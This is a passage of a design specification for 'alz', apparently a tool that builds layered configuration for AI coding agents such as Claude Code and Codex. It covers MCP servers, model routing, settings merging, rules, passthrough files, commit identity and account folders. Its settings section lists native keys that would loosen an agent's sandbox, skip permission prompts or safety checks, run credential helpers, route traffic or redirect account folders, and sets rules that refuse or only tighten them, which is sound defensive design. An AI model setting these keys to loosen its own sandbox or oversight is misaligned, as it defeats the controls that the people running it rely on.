  args: ["@playwright/mcp@latest"]
  env_from: [ ]            # names of env vars to pass through; values are NEVER stored here
```

- A server id matches `^[A-Za-z0-9][A-Za-z0-9_-]{0,63}$`: an ASCII letter or digit, then up
  to 63 ASCII letters, digits, `_` or `-`. Any other key of `mcp.yaml`, whatever it is, is an
  error (code `mcp`) that names the layer and the file and prints the key quoted (§10.1). The
  other servers of the file are still checked. The entries of the manifest's `mcp.enable` follow
  the same grammar (§5.2). The merged servers are an ordered map keyed by server id (TASK-55.5).
- Same id → the most specific definition wins, and the whole entry is replaced.
- Only ids listed in the repo manifest's `mcp.enable` are emitted (allowlist). The rest are
  defined but inactive, which keeps the token budget under control.
- Secrets: definitions may name env vars but must not contain values. The leak guard rejects
  anything that looks like a token.
- A definition's checks stop at its first failing step, which gives one error per server.
- A `command` on an `http` or `sse` server and a `url` on a `stdio` server are ignored.
- An id that `mcp.enable` lists twice is enabled once.
- An id in `mcp.enable` whose definition was refused still gets the "no layer defines it"
  error, unless it was refused for a protected variable (§7.9).
- A layer inside the repository (§7.12) may replace a server that a layer outside the repository
  defined. It then gets the warning `server <id> replaces the definition of layer <layer>, which
  lies outside the repository` (code `mcp`) at its `mcp.yaml`, and the replacement applies (TASK-55.5).
- A protected or malformed `env_from` entry is a `protected-variable` error. It names the file,
  without a line and column (§7.9).

### 7.8 Model routing
`models.yaml`:

```yaml
aliases:                       # logical → per-target concrete model ids
  strong:  { claude: opus,   codex: <codex-strong-model> }
  fast:    { claude: sonnet, codex: <codex-fast-model> }
roles:
  planning: strong
  review:   strong
  implementation: fast
  research: fast
```

- Aliases and roles are deep-merged, and the most specific value wins.
- Each alias maps target names (`claude`, `codex`; from TASK-106 any target id, §5.2
  **Target ids**) to model ids. Any other key in an alias is an error (code `models`) that names
  the file and prints the key quoted (§10.1).
- An agent's `model: inherit` resolves through its `role`. An explicit alias overrides the role.
- Concrete model ids live **only** here, so swapping models is a one-line change in one layer.
- Alias names, role names and concrete model ids are any text that is not blank.
- A `models.yaml` with any problem gives no aliases, roles or default from that layer, not
  even its valid aliases (TASK-55.5.11).

### 7.9 Other settings
`settings.yaml`, namespaced by target:

```yaml
claude: { <native settings.json keys> }
codex:  { <native config.toml keys> }
```

The top level of `settings.yaml` takes only the target names `claude` and `codex` (from TASK-106
any target id, §5.2 **Target ids**), and each value is a mapping; `null` or any other value is an error. Any other top-level key, whatever it is, is an error (code `settings`). The
error names the layer and the file and prints the key quoted (§10.1), and none of that file's
settings are merged. Per target, the merged settings are ordered maps of the keys that passed
these checks (TASK-55.5).

The merge is a deep merge, a left fold in stack order:
- Mappings merge key by key.
- Two arrays are concatenated and de-duplicated, keeping the first occurrence. Two items count as
  the same when they are equal as values, so mappings that differ only in key order are one item
  (TASK-55.5).
- In every other case the more specific value wins, a change of kind included (an array replaced
  by a scalar).

The merged settings are passed through to the target **without validation** beyond a schema
check where one exists.
Keys that duplicate a first-class item (permissions, hooks, MCP, model) are rejected, so
there is only one way to set each thing. Under `codex:` these are `model`, `mcp_servers`, `hooks`,
`approval_policy` and `sandbox_mode` at the top level (`profile` and `profiles` are reserved
keys, below). Because `hooks` and `codex_hooks` duplicate a first-class item wherever they stand,
they are also reserved below the top level, in every `features` mapping: `codex.features`, the
`features` of a profile, or one nested anywhere else under `codex:`.

Each reserved key is a `settings` error. It names the file and a key path chosen by alz, such as
`codex.**.features.hooks`, with `**` for the keys above it, and it never prints the value (TASK-55.5).

**Security-relevant native keys** (TASK-55.5.16). One table in alz decides, for each target,
which native keys `settings.yaml` refuses and which may only get stricter down the stack. It is
the list that the owner approved in TASK-55.5 (2026-11-23), and TASK-76 corrects it.

**Key paths.** A key path names keys from the target's mapping down, joined by `.`. A `*` stands
for any one key, such as a profile name. A `**` stands for any run of keys or list items, so
`**.features.hooks` is `hooks` in a `features` mapping wherever it stands. Every key is checked at
the place its path names, at any depth. A diagnostic prints the table's path, never text of the
layer.

**First-class keys** are refused with the file that sets them instead
(`'<path>' is set through <file>`):
- Claude: `permissions`, `hooks`, `model`, `enabledMcpjsonServers`, `disabledMcpjsonServers`,
  `enableAllProjectMcpServers`, `disableAllHooks` and `autoMemoryDirectory` (a generated key,
  set through `memory.id` in the repo manifest, §7.14; built, TASK-153.3). The build refuses it
  with or without `memory`, so no layer chooses the folder Claude keeps memory in.
- Codex: `model`, `mcp_servers`, `hooks`, `approval_policy` and `sandbox_mode`; `features.hooks`,
  `features.codex_hooks`, `**.features.hooks` and `**.features.codex_hooks`.

**Reserved keys** are refused with a reason (`'<path>' is not set in settings.yaml: <reason>`):
- Claude, a key that runs a command or carries a login: `apiKeyHelper`, `statusLine`,
  `fileSuggestion`, `awsAuthRefresh`, `awsCredentialExport`, `gcpAuthRefresh`,
  `otelHeadersHelper` and `sandbox.credentials`.
- Claude `mcpServers`: Claude Code documents no such settings key (`docs/target-facts.md` §13.4;
  it accepts the key silently), and servers are set through `mcp.yaml`.
- Claude, a key that routes traffic: `sandbox.network.httpProxyPort` and
  `sandbox.network.socksProxyPort`.
- Claude, a plugin source: `enabledPlugins` and `extraKnownMarketplaces`.
- Claude, a key for a scope alz does not write (user or managed settings):
  `sandbox.filesystem.disabled`, `sandbox.allowAppleEvents`, `sandbox.allowNestedUserNamespaces`,
  `sandbox.network.strictAllowlist`, `sandbox.network.allowManagedDomainsOnly`, `autoMode`,
  `skipAutoPermissionPrompt`, `skipDangerousModePermissionPrompt`, `allowManagedHooksOnly`,
  `allowManagedMcpServersOnly`, `managedMcpServers`, `prependPlugins`, `appendPlugins`,
  `pluginConfigs`, `strictKnownMarketplaces`, `blockedMarketplaces`,
  `strictPluginOnlyCustomization`, `syncClaudeAiPlugins`, `allowAllClaudeAiMcps` (managed scope
  only), `sandbox.filesystem.allowManagedReadPathsOnly`, `sandbox.ripgrep`, `sandbox.bwrapPath`,
  `sandbox.socatPath`, `sandbox.network.tlsTerminate`, `processWrapper`, `policyHelper`,
  `sshHostCommands`, `forceLoginGatewayUrl`, `allowManagedPermissionRulesOnly` and
  `disableSideloadFlags`.
- Claude `skipWebFetchPreflight`, which turns off a safety check of Claude Code that no layer
  may lower (TASK-79).
- Claude `forceLoginMethod` and `forceLoginOrgUUID`, which steer how the user signs in, and a
  repository layer may not set that (TASK-79).
- Codex, a key whose values have no order: `auto_review`, `default_permissions`, `permissions`
  and `apps`.
- Codex `profile`: removed by Codex 0.169.0, which refuses it at load (use `--profile`).
- Codex `profiles`, as a whole: a project's `config.toml` ignores it (`docs/target-facts.md`
  §13.7). So no key below it is read, whether `approval_policy`, `sandbox_mode`,
  `model_provider`, `chatgpt_base_url` or `web_search`.
- Codex `windows`, as a whole (`windows.sandbox`, `windows.allow_mxc`): a key for a user or
  managed scope.
- Codex, a plugin source: `plugins` and `marketplaces`.
- Codex, `projects.*.trust_level`, because a layer must not mark a project as trusted.
- Codex, a key that runs a program or routes traffic: `notify`, `model_provider`,
  `model_providers`, `openai_base_url`, `chatgpt_base_url` and `otel`.

**Floor keys** may be set. Once a layer sets one, a more specific layer may only make it
stricter:
- A boolean may only be set to its stricter value.
  - `true` is stricter for Claude `sandbox.enabled`, `sandbox.failIfUnavailable`,
    `disableSkillShellExecution` and `disableClaudeAiConnectors`, and for Codex
    `sandbox_workspace_write.exclude_tmpdir_env_var` and `sandbox_workspace_write.exclude_slash_tmp`.
  - `false` is stricter for Claude `sandbox.autoAllowBashIfSandboxed`,
    `sandbox.allowUnsandboxedCommands`, `sandbox.enableWeakerNestedSandbox`,
    `sandbox.enableWeakerNetworkIsolation`, `sandbox.network.allowAllUnixSockets` and
    `sandbox.network.allowLocalBinding`, and for Codex `sandbox_workspace_write.network_access` and
    `allow_login_shell`.
- Ordered text keeps its rank or moves to a stricter one, and a value that is in no rank may not
  change:
  - Claude `disableAutoMode`: one rank, `disable`. Once a layer sets it, no more specific layer
    may change it. While no layer has set it, it is free;
  - Codex `approvals_reviewer`: `auto_review` and `guardian_subagent`, then `user`;
  - Codex `web_search`: `live`, then `indexed`, then `cached`, then `disabled`. `tools.web_search`
    is not a mode (a boolean or a table, `docs/target-facts.md` §13.8), so it has no ladder; its
    `allowed_domains` is a "no additions" list below.
- A "no additions" list or mapping gains no entry, list item or mapping key at any depth, that a
  more general layer did not set. Settings have no removal syntax, so it cannot shrink either.
  These are Claude `sandbox.excludedCommands`, `sandbox.filesystem.allowWrite`,
  `sandbox.filesystem.allowRead`, `sandbox.ignoreViolations`, `sandbox.network.allowedDomains`,
  `sandbox.network.allowUnixSockets`, `sandbox.network.allowMachLookup`, `allowedHttpHookUrls`,
  `httpHookAllowedEnvVars` and `allowedMcpServers`, and Codex
  `sandbox_workspace_write.writable_roots` and `tools.web_search.allowed_domains`.
- A "union" list only grows: Claude `sandbox.filesystem.denyWrite`, `sandbox.filesystem.denyRead`,
  `sandbox.network.deniedDomains` and `deniedMcpServers`.

**When a floor is broken.** A looser value, a forbidden new entry, or a change of kind, `null`
included, is a `settings` error (`'<path>' is a floor: …`). It names the layer, the file and the
key path, and none of that file's settings are merged. A key that no more general layer set, or
that it set to `null`, is free. This departs from the left fold above for these keys only.

**Facts.** An adapter relies on what one of these keys does only once `docs/target-facts.md`
records it (TASK-76). Until then the table only refuses or constrains the key.

**Typed keys** (TASK-79). Under `claude:`, `settings.yaml` accepts only the keys whose name and
type `docs/target-facts.md` §14 records, and checks the type of each value before alz writes it.
One table in alz holds them (§14.2 lists the rows). A type is a boolean, text, a whole
number, a number, one of a list of texts, a list of one type, a mapping with any text keys and
values of one type (`env`, `modelOverrides`), a mapping with listed keys (`sandbox` and the
others, each key optional, and any other key an error at that depth), or one of several types.
- A key that is not in the table is a `settings` error, at any depth: `'<path>' is not a Claude
  Code settings key that alz accepts (docs/target-facts.md section 14)`. That covers a misspelt
  key, and a key that Claude Code reads from a user or managed scope only (§14.3 lists them).
- A value of another type, `null` included, is a `settings` error: `'<path>' must be …`. The path
  is the table's, with `*` for a key of a mapping with any keys and `[]` for a list item. The error
  names the layer and the file and the line and column, and never prints the value; a key that is
  not in the table is printed as a quoted key. None of that file's settings are merged.
- The security rules above apply on top. A key they refuse is reported once, by them, and is not
  in the typed table; a floor key is accepted and typed (a floor never sees a value of another
  type, because the read refuses it first).
- A number is finite: `.nan`, `.inf` and `-.inf` are a `settings` error like any value of another
  type, naming the file and the key path and printing no value.
- A number also has the range that §14.6 records for its key (`cleanupPeriodDays` at least 1,
  `maxProseWidth` at least 40, `autoCompactWindow` at least 100000, `feedbackSurveyRate` from 0 to 1,
  and so on), and a value outside it is a `settings` error of the same form
  (`'claude.cleanupPeriodDays' must be a whole number of at least 1`), even where Claude Code
  loads it and clamps or ignores it. An entry of `allowedMcpServers` that Claude Code skips (a
  `serverName` with a character other than a letter, digit, hyphen or underscore, or an empty
  `serverCommand`) is refused alike. No other text has a format check: Claude Code loads the
  rest as written (§14.6).
- The check does not look at the syntax of a pattern or a path, or at whether a key has an effect
  in a project file.
- `codex:` has no typed table in this version.

No layer may set `CLAUDE_CONFIG_DIR`, `CODEX_HOME`, `HOME`, `XDG_CONFIG_HOME`,
`XDG_STATE_HOME` or `XDG_CACHE_HOME`, which choose the account folder or locate alz's own
files and the layer cache (§7.13). Each of these is a build error (code `protected-variable`)
that names the layer, the file, a key path chosen by alz and, for a protected name, the
variable, and never the text the layer wrote. A variable name here is a plain name,
`^[A-Za-z_][A-Za-z0-9_]*$`; a key or entry that is anything else (`NAME=x`, a NUL, a space) is
refused, because a spawn would read `CODEX_HOME=/x` as the name `CODEX_HOME` with a value.
Names compare ignoring ASCII case. An `env`, `set` or pattern list of another type cannot be
checked and is refused.
A `shell_environment_policy`, `mcpServers` or `mcp_servers` that is not a mapping is refused
too, because it could carry environment settings that the check cannot see. A pattern that
matches several protected variables gives one error per variable. A `protected-variable`
diagnostic names the file without a line or column.

- `settings.yaml`, Claude: the keys of `claude.env`.
- `settings.yaml`, Codex: `shell_environment_policy` wherever it appears under `codex`
  (profiles included). It builds the environment of Codex's shell commands and, unlike
  Claude's project `env`, is honoured in a trusted project's `.codex/config.toml` (§12 item
  15). A `set` key that names one of the variables is refused. So is any `exclude` entry, and
  any `filters` entry that is not set to `include`, whose pattern matches one of them as Codex
  matches patterns: `*` for any run of characters, `?` for one, and characters equal when
  their lower-case forms are equal (§12 item 15, 'policy patterns'). `include_only` and
  `inherit` are allowed (a known limit, below).
- `mcp.yaml`: an `env_from` entry that names one of them (`env` values are never accepted
  there). A server refused for this does not also get a "no layer defines it" error from
  `mcp.enable`.
- Native agent frontmatter: the `env` of each server under `claude.mcpServers` (a map of
  name to definition, or a list of names and one-entry maps), under `codex.mcp_servers`, and
  a `shell_environment_policy` under `codex`.
  An agent that sets `claude.mcpServers` or `codex.mcp_servers` is refused earlier, as the error
  `agent` of §7.2 and not as `protected-variable` (TASK-55.5.16).
- Passthrough files (§7.11), with the path after `targets/<target>/` compared with ASCII
  case folding. Covered: every path ending in `.claude/settings.json` or
  `.claude/settings.local.json`, every `.mcp.json`, and every `.claude-plugin/*.json`, at any
  depth. Each is parsed as JSON, and one that does not parse is refused. The root `env`, the
  `env` of each `mcpServers` entry and any nested `env` mapping are checked. Also covered:
  every `.claude/agents/**/*.md` frontmatter (`mcpServers`; unparsable frontmatter is
  refused) and every `*.toml` file. These checks apply to every target, because an adapter
  writes whatever path a layer ships under its own target (`targets/claude/.codex/config.toml`
  reaches the repository like `targets/codex/.codex/config.toml`). alz has no TOML parser, so
  a `.toml` file is refused when its text mentions `shell_environment_policy`, or one of the variables as a
  whole name (not preceded or followed by a letter, digit, `_` or `-`; so `/home/user` is a
  mention and `homepage` is not), ignoring ASCII case, or has a `\u`, `\U` or `\x` escape or a
  backslash at the end of a line, which can spell or join a name that a text search cannot
  see. This is stricter than the rules above; a TOML parser may relax it later. A passthrough
  path with a non-ASCII character anywhere is refused, for every target, because a file
  system may fold it into a checked name: on macOS APFS `.mcp.jſon` (a long `ſ`) opens as
  `.mcp.json` and `Settings.json` as `settings.json` (`docs/target-facts.md` §12, 'File names,
  macOS'). Not checked: a plugin's `plugin.json` can name another file for `mcpServers`, and
  that file is not read.

`alz lint` reports these too. Account resolution reads layers from the cache and relies on its
integrity: cache reads are checked against the lock's content hash and git cache keys are
unambiguous (§5.3, §6).

**Limit.** This rule covers declarative configuration only. Hooks, MCP `command` and `args`,
and any other item that runs code can set any variable, so the build cannot promise that no
layer changes the account folder. The real control is that a layer-named account does not apply
until the person allows it (`alz account allow`, §7.13, TASK-50.11). Among Codex's policy keys,
only `set` is a firm guarantee: `include_only` and `inherit` can drop the variables from a
shell command's environment, and that stays allowed.

### 7.10 Path-scoped rules
`rules/<name>.md` holds Markdown with frontmatter `paths: [<globs>]`. It's loaded only when
the agent works on matching files (e.g. `backend.md` → `src/**`).
- Identity is the filename. The most specific layer wins, and the whole file is replaced.
- `mode: extend` in a more specific layer appends its body under a layer heading and
  combines `paths` (union).
- Output: the target's native path-scoped rules (`.claude/rules/` for Claude). For a target
  without them, the adapter emits a nested `AGENTS.md` per directory where the globs resolve
  to one directory. Otherwise it warns.
- Rules are how area conventions stay out of the always-loaded instructions budget.
- A rule that is not `mode: extend` must have `paths`. Without them it is the `rule` error
  `'paths' is required; always-loaded text belongs in instructions/`.
- A glob listed twice in one rule's `paths` is kept once, also on a replace (TASK-55.5.4).
- An `extend` rule with no rule of that name in a more general layer is `unresolved`.

### 7.11 Passthrough (`targets/<target>/…`)
This is the escape hatch for target features the neutral schema doesn't cover. Only a folder
named after a known target (`claude`, `codex`; from TASK-106 any target id, §5.2 **Target ids**)
holds passthrough files; each file below any other folder in `targets/` is an error (code
`passthrough`) that names the file (§4.1). Files are copied into place, and the most specific
layer wins per path. The build warns on each use so passthroughs get turned into first-class
items over time.
- The warning is `raw passthrough to <path>; consider turning it into a first-class item`
  (code `passthrough`). A file below another folder of `targets/` gets the error `this file is
  below a folder of targets/ that is not a target: claude or codex (§7.11)`; from TASK-106 the
  message is `this file is below a folder of targets/ that is not a target id (§5.2)`.
- A refused passthrough file gives its errors only, and no warning (TASK-55.5.12).
- A passthrough file whose path is the path of a generated file, compared after case folding
  (§4.3), is the error `passthrough` at `<layer>:<file>`, with the message `passthrough <path>
  collides with a generated file`, and the generated file is kept. So
  `targets/claude/.claude/Settings.json` collides with `.claude/settings.json` (TASK-55.6).
- The non-ASCII rule of §7.9 applies to every path below `targets/`, in a known target's folder
  or not.
- The protected-variable checks of §7.9 have these limits:
  - A `.toml` file that is not valid UTF-8 cannot be checked and is refused.
  - The TOML text rule reports each protected variable it finds once.
  - A `mcpServers` that is neither a mapping nor a list (a plugin manifest that names another
    file) is not checked, and neither is a JSON file whose root is not an object.
  - Nested `env` mappings are checked down to the JSON reader's depth limit (127 levels, as
    §5.3 "Reading the lock" counts; a deeper file is refused as one that cannot be checked)
    (TASK-55.5.12).

### 7.12 Commit identity
The person who owns the stack declares the identity that every commit is authored and
committed under, in the `layer.yaml` of the stack's first layer (§5.1). A client layer may
override it for that client's repos, for example with a client-issued email:

```yaml
commit_identity:
  name: Your Name
  email: you@example.com
```

This is a *named identity*, for repositories that one person commits in. A repository that
several people commit in declares `each-person` instead (Each person's own identity, at the
end of this section), which says which of the rules below apply to it.

- **Who may declare it.** A layer is *outside the repository* when its source is `github:`
  or a `git:` URL of a remote, or a `path:` (or a `git:` local path or `file://` URL, read
  against the repo root) that resolves outside the repo root both as written and after
  following symlinks, using the file system's own spelling of each name, so a case variant of
  a path inside the repo, and a link outside the repo that points into it, are inside. A
  `git:` argument counts as a local path, whatever it looks like (`x:y`, `file:///dir`), when
  a path of that name exists relative to the repo root, as given or with git's own suffixes
  `/.git`, `.git/.git`, `.git` or `.bundle`, because `git clone` looks for such a path before
  it reads the argument as a URL. Only then is a `file://` URL its absolute path, and a
  `scheme://` or `host:path` argument a remote. The path is looked up from the string as
  written, so the operating system resolves any `..` through symlinks exactly as git will,
  then canonicalised; the inside check and `git clone` both use that canonical path, never the
  URL as written. A local `git:` source (including `file://`) with a `..` segment is a source
  error that names the source, because text and disk can disagree about where it leads. A
  `git:` or `github:` source classed as a remote is cloned with `https` and `ssh` only
  (§6 "Git subprocesses": `-c protocol.allow=never` and the two `always` settings, and a
  `GIT_ALLOW_PROTOCOL` that the user's own can only narrow), so git cannot fall back to a local
  path or run a transport helper (`docs/target-facts.md` §11); a `url.<base>.insteadOf` that rewrites such a
  URL to a local mirror therefore fails to clone. Only two layers may declare `commit_identity`:
  1. the **first stack entry** (normally `personal`), if it is outside the repository;
  2. one **client layer**: a later layer with `kind: client`, `visibility: private` or
     `confidential`, outside the repository (normally the hub's `layer/`, §4.4).

  `kind` stays a free-form label everywhere else (§3.1); `client` has this one meaning. Any
  other declaration is a build error that names the layer: the repo layer (inside the
  repository, whatever its `kind` says), group layers, any other kind, and a public layer
  that calls itself `client`. In the hub repo itself (§4.4) `layer/` is inside the
  repository, so the hub's own commits use the first layer's identity. There is no overlay,
  `~` or remove form. `alz lint` of a single layer checks the shape only, because it cannot
  know the layer's position or source.
- **Which one wins.** The client layer's declaration replaces the first layer's whole
  identity, name and email together; the two are never mixed. Equal values are fine. A
  declaration by a second client layer is a build error naming all the client layers that
  declare, so no further layer can override silently. If only one of the two declares, that one applies.
- **Refusals** (TASK-55.5.13).
  - The build reports every refused declaration as an error (code `identity`; `account` for
    §7.13).
  - A refused first layer leaves no winner, even when a client layer declares too: the
    declarations conflict.
  - A layer whose directory cannot be opened counts as inside the repository.
  - The reasons are `it is inside the repository`,
    `its kind is '<kind>', not 'client'` and `it is public`. `<kind>` comes from the layer and
    is stripped (§10.1, class 1), also in the warning of an ignored `account` declaration
    (TASK-55.7).
  - Account resolution applies its own rule to a layer inside the repository: it ignores the
    declaration, which neither wins nor conflicts (§7.13).
- **Where it came from.** The winning layer is named in the generated Commits section, in
  the `AGENTS.md` header sources, and in every `init`, `build` and `check` report (§9.4).
- **No declaration, no feature.** Nothing is added to `AGENTS.md`, and `init`, `build` and
  `check` run no git command for it and print nothing about it. (`init` still resolves the
  stack to look for a declaration, which fetches remote layers like `build` does.)
- **Validation.** The identity is untrusted layer content and reaches a git subprocess
  (§9.4), so `layer.yaml` parsing rejects it as a schema error unless:
  - the map has exactly the keys `name` and `email`, both strings;
  - `name` is 1 to 128 characters, has no leading or trailing whitespace, does not start with
    `-`, and contains no control character (U+0000–U+001F, U+007F–U+009F, U+2028, U+2029),
    no Unicode format character (category Cf: zero-width, bidi controls, BOM, soft hyphen),
    and no `<`, `>`, backtick or backslash. It does not start or end with `.` `,` `:` `;` `"`
    `'` `\` `<` or `>`: git trims most of these from both ends of a name
    (`docs/target-facts.md` §11), so the declared name could never match what git reports.
    An apostrophe inside a name is allowed;
  - `email` is at most 254 ASCII characters, does not start with `-` and neither starts nor
    ends with `.`, has no format character, and matches
    `^[A-Za-z0-9._%+-]+@[A-Za-z0-9-]+(\.[A-Za-z0-9-]+)+$`.
- **Generated Commits rule.** With a declaration, the build appends this section as the last
  section of `AGENTS.md`, with the winning values in place of `<name>` and `<email>` and the
  winning layer's name in place of `<layer>`, and adds `<layer>@<rev>:layer.yaml` (winning
  layer only) to the header's sources:

  ```markdown
  ## Commits

  - Author and committer of every commit made in a local clone: `<name> <<email>>` (declared by layer `<layer>`). This repository's local git config sets it; never change `user.name` or `user.email`, and never commit locally under a CI, bot or shared identity.
  - A commit made by an agent ends with a `Co-Authored-By:` trailer that names the agent. Use the trailer your tool adds; if it adds none, write one.
  - If `git var GIT_AUTHOR_IDENT` shows another identity, do not commit; report it.
  - Bots that commit on the hosting service, such as release or CI bots, are exempt from this rule.
  ```

  The section is derived from layer content only, so builds stay byte-identical. It counts
  towards the instruction budgets (§5.2). It has no instruction filename, so no layer can
  `mode: replace` or `mode: remove` it. Changing this text changes generated output and needs
  a release note.
- **Attribution is instruction-only.** alz sets no Claude Code or Codex attribution setting
  and relies on no tool behaviour for the trailer (`docs/target-facts.md` §10). A layer may
  still set a target's own attribution keys through `settings.yaml` (§7.9).
- **Setting it up and checking it** is described in §9.4: `alz init` and `alz build --adopt`
  set the repo-local git identity, `alz build` warns about a mismatch, `alz check` fails on one.
- **Scope: people and agents committing in a local clone.** Bots that commit on the hosting
  service (a release bot, a CI workflow) are exempt, and CI runs `alz check --skip-identity`
  (§14). alz never configures a bot identity.
- **Trust.** The repo manifest is repo content and chooses the stack, so a cloned repo could
  name an external layer it controls as the first layer, or as a private `kind: client`
  layer. The rule above stops the repository's own files from declaring an identity, but it
  cannot tell your personal layer from someone else's. Three things limit the damage: only
  the setup commands write (§9.4); they only add missing local keys and never replace one;
  and every write and report names the declaring layer and its source.
- A named identity belongs to one person. In a repository that several people build with a
  named identity, everyone but the owner sees the `build` warning and fails `check`, so they
  pass `--skip-identity` (§10), and the Commits section tells their agents not to commit. Such
  a repository declares `each-person` instead.

**Each person's own identity** (TASK-151.3, decision-44). The generated `AGENTS.md` is
committed, so everyone who works in the repository reads the same Commits section, and alz
cannot tell who runs it without reading something private. A layer therefore says that several
people commit in the repositories it serves, each under their own git identity, with the other
form of the field:

```yaml
commit_identity: each-person
```

- **Form.** `commit_identity` is either a mapping, the named identity above, or the text
  `each-person`, written exactly so. Any other text, and a number, a boolean or a list, is a
  schema error of `layer.yaml` parsing and `alz lint` (code `layer`) that names
  `commit_identity` and never prints the value. `alz lint` of a single layer accepts
  `each-person` in any layer.
- **Who may declare it.** Any layer: the first, a client, a group or the repo layer, public or
  private, inside the repository or outside it. It writes nothing, names nobody and starts no
  git command, and the repository already chooses its own stack, so declaring it gives a layer
  no power that the repository lacks. A named identity keeps the rules above: a layer that may
  not declare one, or a second client layer that declares one, is still a build error, whatever
  else the stack declares.
- **It wins.** When any layer declares `each-person`, it applies, whatever the other layers
  declare and in whatever order; no named identity applies in that build. Several
  `each-person` declarations agree. The most specific layer that declares it, the last in stack
  order, is the declaring layer: the Commits section names it, and the `AGENTS.md` header's
  sources gain `<layer>@<rev>:layer.yaml` for it and for no other declaring layer.
- **Generated Commits rule.** The build appends this section as the last section of `AGENTS.md`
  instead of the named one, with the declaring layer's name in place of `<layer>`. It follows
  the rules of the named section: it is derived from layer content only, counts towards the
  instruction budgets, cannot be replaced or removed by any layer, and a change to its text
  needs a release note.

  ```markdown
  ## Commits

  - Several people commit in this repository (declared by layer `<layer>`), each under their own git identity: a commit made in a local clone is authored and committed by the person who works in that clone, as that person's git config sets it. Never change `user.name` or `user.email`, and never commit locally under a CI, bot or shared identity.
  - A commit made by an agent ends with a `Co-Authored-By:` trailer that names the agent. Use the trailer your tool adds; if it adds none, write one.
  - Bots that commit on the hosting service, such as release or CI bots, are exempt from this rule.
  ```

- **No git identity step.** §9.4 applies to a named identity only. With `each-person`, `alz
  init`, `alz build` (with or without `--adopt`) and `alz check` run no git command for the
  identity, never write `user.name` or `user.email`, and print nothing about it, as without a
  declaration. `alz check` passes without `--skip-identity`, which is still accepted and
  changes nothing. So a teammate's clone keeps the identity its person set, and alz never
  writes one person's identity into another person's clone.
- **A person's own identity in such a repository.** A person who wants a particular identity
  there, such as a client-issued email, sets it in their own git configuration; alz neither
  writes nor checks it.
- **Output.** A stack that declares only named identities, or none, builds the same bytes as
  before. `each-person` changes the layer format and the generated `AGENTS.md`, so it needs a
  minor release with a release note; versions before it refuse the layer with a schema error
  (§5.1).

### 7.13 Account selection
*Planned: TASK-50, decision-15 as amended by decision-16 (the owner's decisions recorded in
TASK-50.1), decision-17 (recorded in TASK-50.7), decision-19 (the root walk, TASK-50.10) and
decision-20 (the writer of `allowed.yaml`, TASK-50.11).
Built so far (TASK-50.8, TASK-50.9, TASK-50.10, TASK-50.11): the `account` field and its name
rule, who may declare it, the refusal of layers that set the account variables (§7.9), the
cache reader and the cache index, the resolver with `alz account which`: the user config and
the allow state as files that are read, the resolution order, the root walk, the environment
source and failing closed, and `alz account allow` with `--remove` and the hint that `alz build`
and `alz check` print. Each other part is not built yet and names the task that builds it:
`alz run` (TASK-50.3), `alz use` and the shell hook (TASK-50.6), `alz doctor` (TASK-50.4) and
`alz account init` (TASK-50.5). Of `alz doctor` only the blocked folders (below) are built
(TASK-55.7); §10.3 gives their lines. The tool facts it relies on are recorded in `docs/target-facts.md` §12 (§12 items 10 to 21
here).*

Claude Code and Codex keep logins, workspace trust and per-user state in an account folder
that an environment variable chooses. alz can choose that folder per repository, so a
client's repositories start on the account that client expects. It is **off by default**: with
no layer declaration and no user config, alz sets no variable, prints nothing about accounts,
and every tool starts on its default account as it does today. alz never reads, copies or
prints a login and never opens a file inside an account folder; §9.1 lists the only
operations it performs there.

A layer names the account for every target, or per target:

```yaml
account: client-a              # every target
```

```yaml
account:                       # per target; a target left out is not decided by this layer
  claude: client-a
  codex: client-a-api
```

**Account names** (built, TASK-50.8). A name matches `^[a-z0-9][a-z0-9-]*$` and has at most 64
characters, and the map's keys are target names (§8). Anything else in the field, such as a path or a secret, is a schema error from
`layer.yaml` parsing and `alz lint`, because the name becomes part of a folder path and of
the shell hook's output. `default` always means the default account (built, TASK-50.10),
and an account name that alz reads from `accounts.yaml`, from `allowed.yaml` or from
`alz account which --use` must match the same rule, or it is ignored with a warning (the
option is refused). A value that breaks the name rule never appears in a warning, so it is
never repeated. A name that `alz run --account` or `alz use` passes is checked the same
way: one that is not an account name fails closed (below) for that target, so `alz run` and
`alz use` stop and it never falls to a lower step, and alz never builds a path from it.
**Folders per target** (TASK-50.2, TASK-50.3). Each target adapter (§8) defines its variable
and its folders, and alz sets only these variables. Account selection for Codex only sets
`CODEX_HOME`, so it needs none of the rest of the Codex adapter (§8.2). The facts behind
this table are §12 items 10 to 18:

| Target | Variable | Default account | Named account `<name>` |
|---|---|---|---|
| `claude` | `CLAUDE_CONFIG_DIR` | variable unset: `~/.claude` plus `~/.claude.json` | `~/.claude-<name>`, with its own `.claude.json` inside |
| `codex` | `CODEX_HOME` | variable unset: `~/.codex` | `~/.codex-<name>` |

The default account is always the variable unset, and it never fails, even when its
folder does not exist yet. alz unsets the variable for it and never exports the default
folder's path: Claude treats `CLAUDE_CONFIG_DIR=~/.claude` as a different account, with
`.claude.json` and the login keyed to that folder, while Codex treats an empty `CODEX_HOME`
as unset and resolves a set one to its real path (§12 items 10 and 11). Neither tool falls
back to the default folder when the variable is set (§12 item 13).
**Who may declare it** (built, TASK-50.8; the run-time handling is built in the resolver and
`alz account which`, TASK-50.10, and `alz run` and the hook will call the same resolver).
The same two layers as `commit_identity`, with the same
test for "outside the repository" and the same build errors (§7.12): the first stack entry,
or one private or confidential `kind: client` layer outside the repository. The client
layer's value replaces the first layer's whole value, a per-target map included; the two
are never mixed. A declaration by any other layer is a build
error that names the layers (and `alz init` prints it as a warning, §10), and, once built,
`alz run`, the shell hook and `alz account which` ignore it and print one warning (the
resolver reports it once, whatever the number of targets). When
two client layers declare, neither applies: the build fails, and resolution reports a
conflict (the cache reader's `conflict` status, TASK-50.9) and applies no declaration. A
declaration by a layer inside the repository, the first layer included, fails the build
but never decides anything in resolution: it is only reported as ignored, so it can neither
win nor create a conflict, and editing `.layer/` never blocks the account (decision-18).
`alz lint` of a single layer checks the shape only. In the hub repo itself (§4.4)
`layer/` is inside the repository and cannot declare, so hub sessions get their account
from the user config's `folders`.
**Layers cannot set the variables** (built, TASK-50.8). No layer may set an account variable, or
the variables that locate the account folders, alz's own files and the layer cache, through
declarative configuration: environment settings, MCP environments, agent frontmatter and
passthrough files (§7.9 lists every form). Items that run code, such as hooks and MCP
commands, are outside this rule; the allow step is the control for those (§7.9 'Limit').
**User config** (built, TASK-50.10). The owner's override lives in
`${XDG_CONFIG_HOME:-~/.config}/agent-layerz/accounts.yaml`. It is written by hand: alz reads
it and never writes or rewrites it. It is machine-local, outside every repository, never
committed and never generated. Account names in it follow the same rule:

```yaml
